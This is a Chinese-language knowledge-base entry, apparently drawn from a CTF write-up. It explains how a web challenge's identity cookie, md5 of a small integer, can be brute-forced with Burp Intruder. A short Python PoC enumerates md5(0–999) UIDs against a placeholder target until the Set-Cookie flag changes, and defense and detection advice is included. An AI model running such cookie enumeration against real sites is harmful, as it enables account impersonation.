---
id: web-generic-auth-cookie-uid-md5-small-int-bruteforce
title: Cookie UID 是 md5(小整数)：Burp Intruder 对 0-999 取 md5 替换 UID 爆破，命中响应头 Set-Cookie 返回 FLAG
type: scenario
domain: web
path: web/generic/auth/cookie
technique: cookie-uid-md5-small-integer-bruteforce
tags:
- web
- cookie
- md5
- brute-force
- burp-intruder
- uid
- enumeration
- weak-identifier
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1338
  verified_at: '2026-12-17T00:00:20+08:00'
  notes: 已对照原文与截图核对：UID=f899139df5e1059396431415e770c6dd=md5(100)、Burp Intruder 对 0-999 取 md5 爆破、命中行响应长度 632 vs 619 且 Set-Cookie 返回正确 FLAG 均与原文一致；已修正一句话结论中 UID 出处（请求 Cookie 而非响应头）、命中判断表述及 PoC（排除 decoy Set-Cookie）；无比赛名/URL/作者/文章ID；原文未给受影响版本，affected_versions 为空正确
url: /docs/web/generic/auth/cookie/web-generic-auth-cookie-uid-md5-small-int-bruteforce/
draft: false
kb_aliases:
- UID=md5(100) 爆破
- cookie md5 枚举
- Burp Intruder md5 字典
- 数字 md5 身份 Cookie 枚举
---

## 一句话结论

响应头 `Set-Cookie: FLAG=...` 返回的 flag 提交时提示 incorrect（decoy）；请求 Cookie 里的 `UID=f899139df5e1059396431415e770c6dd` 正是 md5("100")：既然身份 Cookie 用 `md5(小整数)` 表示，就用 Burp Intruder 把 UID 位置换成 0-999 的 md5 字典爆破其他/正确 UID，命中某 UID 时响应头 Set-Cookie 返回正确 FLAG。

## 原理

- md5 不可逆，但输入空间只有 0-999（最多 1000 个）时可离线预计算字典并全部尝试。
- 站点把 UID 直接以 `md5(数字)` 放进 Cookie 作为身份标识，既没有签名也没有随机性，攻击者可枚举此小空间伪造成正确用户。
- 命中判断：状态码均为 200，正确 UID 的响应长度与其他行不同（原文截图 632 vs 619），且其响应头 Set-Cookie 返回正确 FLAG。

## 触发条件

- 身份 Cookie 的值是确定性哈希（md5/sha1）且值空间小（数字/用户名等）。
- 能观察到响应头差异（Set-Cookie/长度）作为命中 oracle。
- 存在 Burp Intruder 或同等自动化能力。

## 利用步骤

1. 抓包，查看响应头：`Set-Cookie: FLAG=...`（值为 decoy/incorrect）；再取请求 Cookie 中的 `UID=f899139df5e1059396431415e770c6dd`。
2. 用 md5 反查/本地比对确认它等于 `md5("100")`，推断 UID=md5(整数)。
3. Burp Intruder：payload 位置选 Cookie 的 UID 值；payload type Numbers 0-999；Payload Processing 加 Hash md5；Attack。
4. 按响应长度（或 Set-Cookie 变化）找命中项，用该 UID Cookie 重放请求取 FLAG。

## PoC

```python
import hashlib, requests
url = 'http://target/'
decoy = None
for i in range(1000):
    uid = hashlib.md5(str(i).encode()).hexdigest()
    r = requests.get(url, cookies={'UID': uid})
    sc = r.headers.get('Set-Cookie', '')
    if decoy is None:
        decoy = sc          # 非命中响应也带 Set-Cookie: FLAG=...（decoy，提交提示 incorrect）
    if sc and sc != decoy:  # 或按响应长度与多数行不同（Burp 中 632 vs 619）判断命中
        print(i, uid, sc)
        break
```

## 变体与关联

- 变体：空间不局限于 0-999，也可用手机号/工号/用户名等常见字典做 md5 字典。
- 关联：md5 弱哈希/可猜令牌类问题（如 md5(time()) 可猜的记住我 Cookie）。
- 边界：若 Cookie 带签名或加了随机盐，此枚举不成立。

## 检测与防御

- 身份标识使用 CSPRNG 随机 token 或带密钥签名（HMAC）的 Cookie，不要用 md5(小整数)。
- 服务端对同一 IP/会话的枚举行为限速并告警。
- 检测：短时间内大量请求仅 UID Cookie 不同且来自同一来源。
